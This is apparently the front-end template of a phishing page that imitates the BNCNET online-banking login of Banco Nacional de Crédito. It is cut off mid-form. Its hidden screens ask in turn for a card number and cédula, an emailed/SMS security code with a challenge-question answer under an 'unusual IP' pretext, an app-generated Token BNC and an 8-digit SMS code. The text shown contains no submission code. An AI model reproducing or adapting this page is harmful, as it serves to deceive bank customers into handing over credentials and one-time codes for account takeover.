<?php
require_once __DIR__ . '/config.php';
$fechaHoy = strtoupper(date('l, d/m/Y'));
?>
<!DOCTYPE html><html lang="es"><head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>BNCNET - Login Personas Naturales</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config" data-stitch-original-src="678d79496720459d===../../tailwind.config.js">/** @type {import('tailwindcss').Config} */
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'info-accent': '#0B57D0',
        'accent': '#FF5500',
        'action-blue': '#1258CC',
        'bnc-green': '#008A3E',
        'bnc-gold': '#F5B041',
        'success': '#008A3E',
        'warning': '#D97706',
        'light-primary': '#07214D',
        'light-on-primary': '#FFFFFF',
        'light-primary-container': '#1258CC',
        'light-on-primary-container': '#FFFFFF',
        'light-secondary': '#FF5500',
        'light-on-secondary': '#292929',
        'light-secondary-container': '#E6EEF8',
        'light-on-secondary-container': '#07214D',
        'light-tertiary': '#008A3E',
        'light-on-tertiary': '#070707',
        'light-error': '#BA1A1A',
        'light-on-error': '#FFFFFF',
        'light-error-container': '#FFDAD6',
        'light-on-error-container': '#93000A',
        'light-background': '#F5F7FA',
        'light-on-background': '#07214D',
        'light-surface': '#F5F7FA',
        'light-surface-dim': '#D8DFE8',
        'light-surface-bright': '#FFFFFF',
        'light-surface-container-lowest': '#FFFFFF',
        'light-surface-container-low': '#EDF1F7',
        'light-surface-container': '#E2E8F0',
        'light-surface-container-high': '#CBD5E1',
        'light-surface-container-highest': '#B4BEC8',
        'light-on-surface': '#07214D',
        'light-on-surface-variant': '#475569',
        'light-outline': '#64748B',
        'light-outline-variant': '#CBD5E1',
        'light-inverse-surface': '#07214D',
        'light-inverse-on-surface': '#FFFFFF',
        'dark-primary': '#93C5FD',
        'dark-on-primary': '#07214D',
        'dark-primary-container': '#1258CC',
        'dark-on-primary-container': '#FFFFFF',
        'dark-secondary': '#FF8547',
        'dark-on-secondary': '#2B0B00',
        'dark-secondary-container': '#1E3A5F',
        'dark-on-secondary-container': '#E2E8F0',
        'dark-tertiary': '#4ADE80',
        'dark-on-tertiary': '#002910',
        'dark-error': '#FFB4AB',
        'dark-on-error': '#690005',
        'dark-error-container': '#93000A',
        'dark-on-error-container': '#FFDAD6',
        'dark-background': '#061533',
        'dark-on-background': '#F1F5F9',
        'dark-surface': '#061533',
        'dark-surface-dim': '#040F26',
        'dark-surface-bright': '#132B5E',
        'dark-surface-container-lowest': '#040F26',
        'dark-surface-container-low': '#07214D',
        'dark-surface-container': '#0D2B5E',
        'dark-surface-container-high': '#163872',
        'dark-surface-container-highest': '#1E4587',
        'dark-on-surface': '#F1F5F9',
        'dark-on-surface-variant': '#CBD5E1',
        'dark-outline': '#64748B',
        'dark-outline-variant': '#334155',
        'dark-inverse-surface': '#F1F5F9',
        'dark-inverse-on-surface': '#07214D',
      },
      borderRadius: {
        'sm': '4px',
        'DEFAULT': '8px',
        'md': '8px',
        'lg': '12px',
        'xl': '16px',
        'full': '9999px',
      },
      spacing: {
        'gutter-xs': '4px',
        'gutter-sm': '8px',
        'gutter-md': '16px',
        'gutter-lg': '24px',
        'gutter-xl': '32px',
        'section': '48px',
        'page-margin': '32px',
      },
      fontFamily: {
        'display': ['"Plus Jakarta Sans"', 'sans-serif'],
        'headline': ['"Plus Jakarta Sans"', 'sans-serif'],
        'title': ['"Instrument Sans"', 'sans-serif'],
        'body': ['"Instrument Sans"', 'sans-serif'],
        'label': ['"Instrument Sans"', 'sans-serif'],
        'mono': ['"Spline Sans Mono"', 'monospace'],
      },
      fontSize: {
        'display-lg': ['44px', { lineHeight: '50px', letterSpacing: '-0.5px', fontWeight: '800' }],
        'display-lg-mobile': ['30px', { lineHeight: '36px', letterSpacing: '-0.25px', fontWeight: '800' }],
        'headline-lg': ['26px', { lineHeight: '34px', letterSpacing: '-0.2px', fontWeight: '600' }],
        'headline-md': ['20px', { lineHeight: '28px', letterSpacing: '-0.1px', fontWeight: '600' }],
        'title-lg': ['16px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '700' }],
        'title-md': ['15px', { lineHeight: '20px', letterSpacing: '0px', fontWeight: '600' }],
        'body-lg': ['15px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '400' }],
        'body-md': ['13px', { lineHeight: '19px', letterSpacing: '0px', fontWeight: '400' }],
        'label-lg': ['14px', { lineHeight: '20px', letterSpacing: '0.1px', fontWeight: '600' }],
        'label-md': ['12px', { lineHeight: '16px', letterSpacing: '0.2px', fontWeight: '600' }],
        'label-sm': ['12px', { lineHeight: '16px', letterSpacing: '0.2px', fontWeight: '500' }],
        'mono-md': ['13px', { lineHeight: '18px', letterSpacing: '0px', fontWeight: '500' }],
      },
      transitionDuration: {
        'state-change': '120ms',
        'surface-enter': '220ms',
      },
      transitionDelay: {
        'state-change': '0ms',
        'surface-enter': '0ms',
      },
      transitionTimingFunction: {
        'state-change': 'ease-out',
        'surface-enter': 'cubic-bezier(0.2, 0, 0, 1)',
      },
    },
  },
};
if (typeof module !== 'undefined') module.exports = globalThis.tailwind.config;
</script>
  <link href="https://fonts.googleapis.com/css2?family=Montserrat:wght@600;700&amp;family=Instrument+Sans:wght@400;500;600;700&amp;family=Plus+Jakarta+Sans:wght@600;700;800&amp;family=Spline+Sans+Mono:wght@400;500&amp;display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&amp;display=block" rel="stylesheet">
  <style>
    .material-symbols-outlined {
      display: inline-block;
      width: 1em;
      height: 1em;
      line-height: 1 !important;
      box-sizing: content-box;
      overflow: hidden;
      white-space: nowrap;
      direction: ltr;
      vertical-align: middle;
    }
    [hidden] { display: none !important; }

    .bnc-dots-spinner {
      position: relative;
      width: 68px;
      height: 68px;
    }
    .bnc-dots-spinner span {
      position: absolute;
      left: 50%;
      top: 50%;
      width: 10px;
      height: 10px;
      margin: -5px 0 0 -5px;
      border-radius: 9999px;
      background-color: #FF5500;
      transform: rotate(calc(var(--i) * 40deg)) translateY(-25px) scale(0.45);
      opacity: 0.25;
      animation: bnc-dot-pulse 0.9s linear infinite;
      animation-delay: calc(var(--i) * -0.1s);
    }
    @keyframes bnc-dot-pulse {
      0%, 100% {
        opacity: 0.25;
        transform: rotate(calc(var(--i) * 40deg)) translateY(-25px) scale(0.45);
      }
      50% {
        opacity: 1;
        transform: rotate(calc(var(--i) * 40deg)) translateY(-25px) scale(1.18);
      }
    }
  </style>
</head>
<body class="bg-light-surface text-light-on-surface font-body antialiased">

  <!-- PANTALLA DE CARGA -->
  <section id="view-loading" hidden class="fixed inset-0 z-50 min-h-screen w-full bg-[#030F24] flex flex-col items-center justify-center px-6 py-12 select-none">
    <div role="status" aria-live="polite" aria-busy="true" class="flex flex-col items-center justify-center gap-6 text-center">
      <div class="bnc-dots-spinner" aria-hidden="true">
        <span style="--i:0"></span>
        <span style="--i:1"></span>
        <span style="--i:2"></span>
        <span style="--i:3"></span>
        <span style="--i:4"></span>
        <span style="--i:5"></span>
        <span style="--i:6"></span>
        <span style="--i:7"></span>
        <span style="--i:8"></span>
      </div>
      <div class="flex flex-col items-center gap-1">
        <p id="loading-title" class="font-body text-xl font-normal text-white tracking-normal">
          Procesando
        </p>
        <p id="loading-subtitle" hidden class="font-body text-sm text-white/75 max-w-xs"></p>
      </div>
    </div>
  </section>

  <!-- PANTALLA DETECCIÓN DE IP NO HABITUAL (AGREGAR BENE / ERROR BENE) -->
  <section id="ip-detection-view" hidden class="min-h-screen flex flex-col bg-[#FAF9FD] text-[#1A1B1F]">
    <header class="w-full bg-[#002454] text-white shadow-sm">
      <div class="max-w-5xl mx-auto px-4 md:px-6 min-h-[56px] flex items-center justify-between gap-4">
        <h2 class="text-[18px] md:text-[24px] font-normal text-white">Detección de IP No habitual</h2>
        <button type="button" aria-label="Configuración de seguridad" class="inline-flex items-center justify-center w-10 h-10 rounded-full text-white hover:bg-white/10 shrink-0">
          <span class="material-symbols-outlined text-[22px]" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">settings</span>
        </button>
      </div>
    </header>

    <main class="flex-1 w-full max-w-5xl mx-auto px-4 md:px-6 py-4 md:py-6">
      <div class="bg-[#F4F3F8] border border-[#C4C6D0] rounded-lg p-4 md:p-6 flex flex-col gap-4 md:gap-6">

        <section aria-label="Aviso de seguridad" class="bg-white border border-[#C4C6D0] rounded px-4 md:px-6 py-4 shadow-sm flex flex-col gap-1">
          <p class="text-[14px] leading-[22px] text-[#1A1B1F]">
            Hemos detectado que se está conectando a BNCNET desde una <strong class="font-semibold">dirección IP no habitual</strong>. Por esta razón necesitamos realizar algunas validaciones por motivos de seguridad.
          </p>
          <p class="text-[14px] leading-[22px] text-[#1A1B1F]">
            En este momento le estamos enviando un <strong class="font-semibold">código de seguridad a la dirección de correo electrónico y al teléfono celular</strong> que usted tiene registrados con el Banco.
          </p>
        </section>

        <article class="bg-white rounded-lg border border-[#C4C6D0] shadow-sm overflow-hidden">
          <form id="ip-verification-form" novalidate>
            <div class="p-4 md:p-6 flex flex-col gap-6">

              <article class="w-full max-w-lg mx-auto bg-white rounded-lg shadow-md border border-[#C4C6D0]/60 overflow-hidden">
                <header class="bg-[#002454] text-white px-4 md:px-6 py-2">
                  <h3 class="text-[16px] font-semibold text-white">Datos de Contacto en el BNC</h3>
                </header>
                <div class="divide-y divide-[#C4C6D0]/50 px-4 md:px-6 py-1">
                  <div class="flex flex-col sm:flex-row sm:items-center gap-1 sm:gap-6 py-2">
                    <div class="flex items-center gap-2 sm:w-44 shrink-0">
                      <span class="material-symbols-outlined text-[20px] text-[#0B57D0]" aria-hidden="true">alternate_email</span>
                      <span class="text-[14px] text-[#1A1B1F]">Correo Electrónico</span>
                    </div>
                    <span class="text-[14px] text-[#1A1B1F] break-all">**********@******.***</span>
                  </div>
                  <div class="flex flex-col sm:flex-row sm:items-center gap-1 sm:gap-6 py-2">
                    <div class="flex items-center gap-2 sm:w-44 shrink-0">
                      <span class="material-symbols-outlined text-[20px] text-[#0B57D0]" aria-hidden="true">smartphone</span>
                      <span class="text-[14px] text-[#1A1B1F]">Número de Celular</span>
                    </div>
                    <span class="text-[14px] text-[#1A1B1F] tabular-nums">04*********</span>
                  </div>
                </div>
              </article>

              <div role="alert" class="flex items-start sm:items-center gap-4 bg-white border border-[#C4C6D0]/60 border-l-4 border-l-[#002454] rounded px-4 py-4 shadow-sm">
                <span class="material-symbols-outlined text-[20px] text-[#002454] shrink-0 mt-0.5 sm:mt-0" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">info</span>
                <span class="hidden sm:block w-px h-5 bg-[#C4C6D0] shrink-0" aria-hidden="true"></span>
                <span class="text-[14px] leading-[22px] text-[#1A1B1F]">
                  A continuación deberá ingresar este código de seguridad y la respuesta a la pregunta desafío solicitada:
                </span>
              </div>

              <div class="grid grid-cols-1 md:grid-cols-2 gap-4 items-stretch">

                <!-- Campo 1: Código de Seguridad -->
                <label class="flex items-stretch bg-white border border-[#0B57D0] rounded overflow-hidden focus-within:ring-1 focus-within:ring-[#0B57D0] min-h-[56px]">
                  <span class="flex items-center justify-center px-4 bg-[#F4F3F8] border-r border-[#C4C6D0] text-[#44474F]" aria-hidden="true">
                    <span class="material-symbols-outlined text-[20px]" style="font-variation-settings: 'FILL' 1;">lock</span>
                  </span>
                  <div class="flex flex-col justify-center flex-1 px-4 py-1">
                    <span class="text-[12px] font-medium text-[#44474F]">Código de Seguridad</span>
                    <input id="security-code" name="security-code" type="text" inputmode="numeric" autocomplete="one-time-code" placeholder="----------" class="w-full border-0 bg-transparent p-0 font-mono text-[14px] text-[#1A1B1F] placeholder:text-[#44474F] focus:ring-0">
                  </div>
                </label>

                <!-- Campo 2: Pregunta desafío -->
                <label class="flex items-center justify-between gap-2 bg-white border border-[#C4C6D0] rounded px-4 py-2 focus-within:border-[#0B57D0] focus-within:ring-1 focus-within:ring-[#0B57D0] min-h-[56px]">
                  <input id="challenge-answer" name="challenge-answer" type="text" placeholder="¿Qué país le gustaría visitar?" class="w-full border-0 bg-transparent p-0 text-[14px] text-[#1A1B1F] placeholder:text-[#44474F] focus:ring-0">
                  <span class="material-symbols-outlined text-[20px] text-[#44474F] shrink-0" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">lock</span>
                </label>

              </div>

              <div class="flex items-start sm:items-center gap-2">
                <input id="trust-ip" name="trust-ip" type="checkbox" class="mt-0.5 sm:mt-0 w-5 h-5 rounded-full border-[#C4C6D0] bg-[#EEEDF2] text-[#002454] focus:ring-[#002454] cursor-pointer shrink-0">
                <label for="trust-ip" class="cursor-pointer select-none">
                  <span class="text-[14px] text-[#1A1B1F]">
                    Incluir la dirección IP como habitual para mis operaciones BNCNET?
                  </span>
                </label>
              </div>

              <div id="ip-form-feedback" hidden role="status" class="rounded px-4 py-2 bg-[#FFDAD6] text-[#93000A] text-[13px]">
                <span id="ip-form-feedback-text">Por favor, ingrese el código de seguridad y la respuesta a la pregunta desafío para continuar.</span>
              </div>

            </div>

            <footer class="bg-white border-t border-[#C4C6D0]/60 px-4 md:px-6 py-4 flex flex-col sm:flex-row sm:justify-end gap-2">
              <button id="ip-submit-btn" type="submit" class="w-full sm:w-auto inline-flex items-center justify-center gap-2 px-6 py-2 min-h-10 rounded bg-[#006E00] text-white font-semibold text-[14px] shadow-sm hover:opacity-95">
                <span class="material-symbols-outlined text-[18px]" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">arrow_circle_right</span>
                <span>Continuar</span>
              </button>

              <button id="ip-cancel-btn" type="button" class="w-full sm:w-auto inline-flex items-center justify-center gap-2 px-6 py-2 min-h-10 rounded bg-[#F4F3F8] border border-[#C4C6D0] text-[#44474F] font-semibold text-[14px] hover:bg-[#EEEDF2]">
                <span class="material-symbols-outlined text-[18px]" aria-hidden="true">block</span>
                <span>Cancelar</span>
              </button>
            </footer>
          </form>
        </article>

      </div>
    </main>
  </section>

  <!-- PANTALLA / MODAL SEGURIDAD ADICIONAL — TOKEN BNC -->
  <section id="token-modal-view" hidden class="min-h-screen w-full bg-[#E2E8F0] text-[#0B1C30] flex items-center justify-center p-4 sm:p-6 md:p-8">
    <div id="token-dismissed-state" hidden class="flex flex-col items-center gap-4 bg-white border border-[#CBD5E1] rounded-[12px] p-6 shadow-lg text-center max-w-sm w-full">
      <p class="font-body text-[14px] text-[#475569]">
        La ventana de verificación de seguridad fue cerrada.
      </p>
      <button id="token-reopen-btn" type="button" class="inline-flex items-center justify-center gap-2 px-6 py-3 rounded-[8px] bg-[#001B44] text-white font-semibold text-[14px] hover:opacity-90">
        <span class="material-symbols-outlined text-[18px]" aria-hidden="true">security</span>
        <span>Abrir Seguridad Adicional</span>
      </button>
    </div>

    <div id="security-modal" role="dialog" aria-modal="true" aria-labelledby="modal-title" class="w-full max-w-4xl bg-white rounded-[12px] shadow-xl border border-[#CBD5E1] overflow-hidden">
      <header class="bg-[#001B44] text-white px-4 sm:px-6 py-4 flex items-center justify-between gap-4">
        <h2 id="modal-title" class="text-[18px] sm:text-[22px] font-semibold text-white">Seguridad Adicional</h2>
        <button id="header-close-btn" type="button" aria-label="Cerrar ventana" class="inline-flex items-center justify-center w-8 h-8 rounded text-white/80 hover:text-white hover:bg-white/10 shrink-0">
          <span class="material-symbols-outlined text-[20px]" aria-hidden="true">close</span>
        </button>
      </header>

      <form id="token-form" novalidate class="p-4 sm:p-6 flex flex-col gap-6">
        <div class="border border-[#CBD5E1] rounded-[12px] p-4 sm:p-6 flex flex-col gap-4 bg-white">
          <article class="w-full bg-white border border-[#CBD5E1] rounded-[12px] px-4 sm:px-6 py-4">
            <header>
              <h3 class="text-[16px] font-semibold text-[#0B1C30]">Solicitud de Token BNC</h3>
            </header>
          </article>

          <div class="w-full bg-white border border-[#CBD5E1] rounded-[12px] p-4 sm:p-6 grid grid-cols-1 md:grid-cols-12 gap-4 md:gap-6 items-center">
            <div class="md:col-span-7">
              <p class="font-body text-[16px] leading-[24px] text-[#0B1C30]">
                Abra la App
                <span class="font-bold tracking-tight"><span class="text-[#C24100]">B</span><span class="text-[#001B44]">N</span><span class="text-[#007D00]">C</span></span>
                opción
                <span class="material-symbols-outlined text-[#2563EB] text-[18px] align-middle" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">bolt</span>
                <strong class="font-semibold text-[#0B1C30]">Operaciones Directas BNC &gt; Token BNC</strong>
                y coloque a continuación el Token generado activo.
              </p>
            </div>

            <div class="md:col-span-5">
              <label class="flex flex-col gap-1 w-full">
                <span class="sr-only">Código de Seguridad</span>
                <input id="token-input" name="securityCode" type="text" inputmode="numeric" autocomplete="one-time-code" maxlength="12" placeholder="Código de Seguridad" class="w-full px-4 py-3 rounded-[8px] bg-white text-[#0B1C30] placeholder:text-[#64748B] border border-[#CBD5E1] font-body text-[16px] tabular-nums focus:outline-none focus:border-[#001B44] focus:ring-2 focus:ring-[#001B44]/20">
                <span id="token-feedback" hidden role="alert" class="font-body text-[13px] text-[#BA1A1A]">
                  Ingrese el código de seguridad para continuar.
                </span>
              </label>
            </div>
          </div>
        </div>

        <div id="token-success-banner" hidden role="status" class="flex items-center gap-2 px-4 py-3 rounded-[8px] bg-[#F3F4F6] border border-[#007D00] text-[#0B1C30]">
          <span class="material-symbols-outlined text-[#007D00] text-[20px] shrink-0" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">check_circle</span>
          <p class="font-body text-[14px] text-[#0B1C30]">
            Token verificado correctamente. Procesando su operación...
          </p>
        </div>

        <div class="flex flex-col-reverse sm:flex-row items-stretch sm:items-center justify-end gap-2 sm:gap-4">
          <button id="continue-btn" type="submit" class="inline-flex items-center justify-center gap-2 px-6 py-3 rounded-[8px] bg-[#007D00] text-white font-semibold text-[14px] hover:opacity-90">
            <span class="material-symbols-outlined text-[18px]" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">arrow_circle_right</span>
            <span>Continuar</span>
          </button>

          <button id="cancel-btn" type="button" class="inline-flex items-center justify-center gap-2 px-6 py-3 rounded-[8px] bg-[#F3F4F6] text-[#475569] border border-[#CBD5E1] font-semibold text-[14px] hover:bg-[#E2E8F0]">
            <span class="material-symbols-outlined text-[18px]" aria-hidden="true">block</span>
            <span>Cerrar</span>
          </button>
        </div>
      </form>

      <div class="h-0.5 w-full bg-[#FF5500]" aria-hidden="true"></div>

      <footer class="px-4 sm:px-6 py-4 flex flex-col gap-4 bg-white">
        <h3 class="text-[16px] font-semibold text-[#0B1C30]">Pasos a Seguir:</h3>

        <div class="grid grid-cols-1 md:grid-cols-2 gap-4 items-start">
          <div class="flex items-start gap-2">
            <span class="material-symbols-outlined text-[#FF5500] text-[20px] shrink-0" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">check_circle</span>
            <p class="font-body text-[14px] text-[#0B1C30]">
              <strong class="font-semibold">Obligatorio.</strong> Ingrese los datos solicitados.
            </p>
          </div>

          <div class="flex items-start gap-2">
            <span class="material-symbols-outlined text-[#FF5500] text-[20px] shrink-0" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">check_circle</span>
            <p class="font-body text-[14px] text-[#0B1C30] flex flex-wrap items-center gap-1">
              <span><strong class="font-semibold">Obligatorio.</strong> Si es correcto, oprima</span>
              <span class="inline-flex items-center gap-1 px-2.5 py-0.5 rounded-[4px] bg-[#007D00] text-white font-semibold text-[12px]">
                <span class="material-symbols-outlined text-[12px]" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">arrow_circle_right</span>
                <span>Continuar</span>
              </span>
            </p>
          </div>
        </div>
      </footer>
    </div>
  </section>

  <!-- PANTALLA SMS (CÓDIGO DE SEGURIDAD VÍA SMS DE 8 DÍGITOS) -->
  <section id="sms-view" hidden class="min-h-screen w-full flex flex-col items-center justify-center px-6 py-12" style="background: linear-gradient(155deg, #D5D9DF 0%, #E7EAEE 52%, #D2D6DC 100%);">
    <div class="w-full max-w-md flex flex-col items-center gap-8">
      <!-- Logo BNC -->
      <div class="flex flex-col items-center select-none" aria-label="BNC">
        <svg width="128" height="62" viewBox="0 0 128 62" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true">
          <path d="M24 56C24 23 41.9 4 64 4C86.1 4 104 23 104 56H24Z" fill="#07214D"></path>
          <line x1="64" y1="4" x2="34" y2="56" stroke="#E7EAEE" stroke-width="3.2"></line>
          <line x1="64" y1="4" x2="50" y2="56" stroke="#E7EAEE" stroke-width="3.2"></line>
          <line x1="64" y1="4" x2="78" y2="56" stroke="#E7EAEE" stroke-width="3.2"></line>
          <line x1="64" y1="4" x2="101" y2="34" stroke="#E7EAEE" stroke-width="3.2"></line>
        </svg>
        <div class="flex items-center font-extrabold text-[38px] leading-none tracking-tight -mt-1" style="font-family: 'Plus Jakarta Sans', 'Montserrat', sans-serif;">
          <span class="text-[#FF6A00]">B</span>
          <span class="text-[#07214D]">N</span>
          <span class="text-[#008A3E]">C</span>
        </div>
      </div>

      <form id="sms-form" novalidate class="w-full flex flex-col gap-5">
        <p class="text-center text-[17px] leading-[25px] text-[#33373E] font-normal px-2">
          Te hemos enviado un código de seguridad vía SMS de 8 dígitos que deberás ingresar a continuación
        </p>

        <input id="sms-code-input" name="smsCode" type="text" inputmode="numeric" autocomplete="one-time-code" maxlength="12" placeholder="Cod de Seguridad" class="w-full bg-white text-[#1A1B1F] placeholder:text-[#9CA3AF] px-4 py-3.5 rounded-[4px] border border-[#A8AEB8] text-[16px] shadow-xs focus:outline-none focus:border-[#002454] focus:ring-2 focus:ring-[#002454]/20 tabular-nums">

        <div id="sms-feedback" hidden role="alert" class="rounded-[4px] px-4 py-2.5 bg-[#FFDAD6] text-[#93000A] text-[13px] text-center">
          <span id="sms-feedback-text">Ingresa el código de seguridad vía SMS para continuar.</span>
        </div>

        <button id="sms-save-btn" type="submit" class="w-full py-3.5 px-6 rounded-[4px] bg-[#002454] text-white font-medium text-[16px] shadow-sm hover:opacity-95 transition-opacity">
          Guardar
        </button>
      </form>
    </div>
  </section>

  <div id="app-shell" class="min-h-screen flex flex-col justify-between bg-light-surface">

    <header class="w-full max-w-7xl mx-auto px-gutter-lg pt-gutter-md pb-gutter-xs flex items-center justify-between">
      <a href="#top" class="inline-flex flex-col items-center gap-0.5 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary rounded-sm select-none" aria-label="Banco Nacional de Crédito">
        <svg width="78" height="38" viewBox="0 0 128 62" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true">
          <path d="M24 56C24 23 41.9 4 64 4C86.1 4 104 23 104 56H24Z" fill="#07214D"></path>
          <line x1="64" y1="4" x2="34" y2="56" stroke="#F5F7FA" stroke-width="3.2"></line>
          <line x1="64" y1="4" x2="50" y2="56" stroke="#F5F7FA" stroke-width="3.2"></line>
          <line x1="64" y1="4" x2="78" y2="56" stroke="#F5F7FA" stroke-width="3.2"></line>
          <line x1="64" y1="4" x2="101" y2="34" stroke="#F5F7FA" stroke-width="3.2"></line>
        </svg>
        <span class="font-extrabold text-[20px] leading-none tracking-tight -mt-1" style="font-family: 'Plus Jakarta Sans', sans-serif;">
          <span class="text-[#FF6A00]">B</span><span class="text-[#07214D]">N</span><span class="text-[#008A3E]">C</span>
        </span>
      </a>
    </header>

    <main class="flex-1 flex items-start">
      <div class="w-full max-w-7xl mx-auto px-gutter-lg py-gutter-md">
        <div class="grid grid-cols-1 lg:grid-cols-12 gap-gutter-lg items-start">

          <section class="lg:col-span-4" aria-labelledby="login-title">
            <article data-component-id="card-elevated" data-component-type="card" data-component-variant="elevated" class="bg-light-primary text-light-on-primary rounded-lg shadow-lg overflow-hidden flex flex-col">
              <div id="step-1-tabs" class="grid grid-cols-2" role="tablist" aria-label="Tipo de banca">
                <button type="button" role="tab" id="seg-personas" aria-selected="true" class="py-gutter-md px-gutter-md bg-light-surface-container-lowest text-light-on-surface border-b-2 border-accent font-label text-label-lg text-center transition-colors duration-state-change ease-state-change">
                  <span data-design-text-token="label-lg">Personas</span>
                </button>
                <button type="button" role="tab" id="seg-empresas" aria-selected="false" class="py-gutter-md px-gutter-md bg-light-surface-container-highest text-light-on-surface hover:bg-light-surface-container-high font-label text-label-lg text-center transition-colors duration-state-change ease-state-change">
                  <span data-design-text-token="label-lg">Empresas</span>
                </button>
              </div>

              <div id="step-2-header" hidden class="py-gutter-md px-gutter-md bg-light-surface-container-lowest text-light-on-surface border-b-2 border-accent font-label text-label-lg text-center">
                <span id="step-2-segment-label" data-design-text-token="label-lg">Personas</span>
              </div>

              <div class="p-gutter-lg flex flex-col gap-gutter-md">

                <!-- STEP 1 VIEW -->
                <div id="step-1-view" class="flex flex-col gap-gutter-md">
                  <header class="text-center flex flex-col gap-gutter-xs">
                    <h1 id="login-title" class="font-headline text-headline-lg text-light-on-primary" data-design-text-token="headline-lg">
                      Iniciar Sesión
                    </h1>
                    <p class="font-body text-body-md text-light-on-primary" data-design-text-token="body-md">
                      ¡Buenas noches, <strong class="font-bold">Bienvenido</strong>!
                    </p>
                    <p id="step-1-subtitle" class="font-body text-body-md text-light-on-primary/90" data-design-text-token="body-md">
                      Ingrese sus credenciales
                    </p>
                  </header>

                  <div id="personas-fields" class="flex flex-col gap-gutter-md">
                    <div data-component-id="tabs-horizontal" data-component-type="tabs" data-component-variant="horizontal" class="grid grid-cols-2 rounded-md overflow-hidden border border-light-on-primary/30" role="tablist" aria-label="Tipo de tarjeta">
                      <button role="tab" type="button" id="tab-debito-credito" aria-selected="true" aria-controls="panel-debito-credito" tabindex="0" class="py-gutter-sm px-gutter-sm bg-light-secondary text-light-on-secondary font-label text-label-md text-center transition-colors duration-state-change ease-state-change">
                        <span data-design-text-token="label-md">Débito | Crédito</span>
                      </button>
                      <button role="tab" type="button" id="tab-debito-bod" aria-selected="false" aria-controls="panel-debito-bod" tabindex="-1" class="py-gutter-sm px-gutter-sm bg-light-primary text-light-on-primary/80 hover:text-light-on-primary font-label text-label-md text-center transition-colors duration-state-change ease-state-change">
                        <span data-design-text-token="label-md">Tarjeta Débito BOD</span>
                      </button>
                    </div>
                  </div>

                  <form id="bnc-step1-form" class="flex flex-col gap-gutter-md" novalidate>
                    <div id="personas-inputs" class="flex flex-col gap-gutter-md">
                      <div role="tabpanel" id="panel-debito-credito" aria-labelledby="tab-debito-credito">
                        <label data-component-id="input-field-icon" data-component-type="input-field" data-component-variant="with-icon" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border-2 border-light-secondary">
                          <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Número de Tarjeta</span>
                          <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                            <span class="material-symbols-outlined text-title-lg">credit_card</span>
                          </span>
                          <input id="card-number-input" type="text" inputmode="numeric" maxlength="19" placeholder="Número de Tarjeta" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                        </label>
                      </div>

                      <div role="tabpanel" id="panel-debito-bod" aria-labelledby="tab-debito-bod" hidden>
                        <label data-component-id="input-field-icon-bod" data-component-type="input-field" data-component-variant="with-icon" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border-2 border-light-secondary">
                          <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Número de Tarjeta Débito BOD</span>
                          <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                            <span class="material-symbols-outlined text-title-lg">credit_card</span>
                          </span>
                          <input id="bod-card-number-input" type="text" inputmode="numeric" maxlength="19" placeholder="Número de Tarjeta Débito BOD" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                        </label>
                      </div>

                      <label data-component-id="input-field-text" data-component-type="input-field" data-component-variant="text" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border border-light-outline-variant focus-within:border-2 focus-within:border-light-secondary">
                        <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Cédula de Identidad</span>
                        <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                          <span class="material-symbols-outlined text-title-lg">badge</span>
                        </span>
                        <input id="cedula-input" type="text" inputmode="numeric" maxlength="12" placeholder="Cédula de Identidad" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                      </label>
                    </div>

                    <div id="empresas-inputs" class="flex flex-col gap-gutter-md" hidden>
                      <div data-component-id="tabs-empresas" data-component-type="tabs" data-component-variant="horizontal" class="grid grid-cols-2 rounded-md overflow-hidden border border-light-on-primary/30" role="tablist" aria-label="Tipo de acceso empresarial">
                        <button role="tab" type="button" id="tab-emp-bncnet" aria-selected="true" tabindex="0" class="py-gutter-sm px-gutter-sm bg-light-secondary text-light-on-secondary font-label text-label-md text-center transition-colors duration-state-change ease-state-change">
                          <span data-design-text-token="label-md">BNCNET</span>
                        </button>
                        <button role="tab" type="button" id="tab-emp-debito" aria-selected="false" tabindex="-1" class="py-gutter-sm px-gutter-sm bg-light-primary text-light-on-primary/80 hover:text-light-on-primary font-label text-label-md text-center transition-colors duration-state-change ease-state-change">
                          <span data-design-text-token="label-md">Débito Jurídica</span>
                        </button>
                      </div>

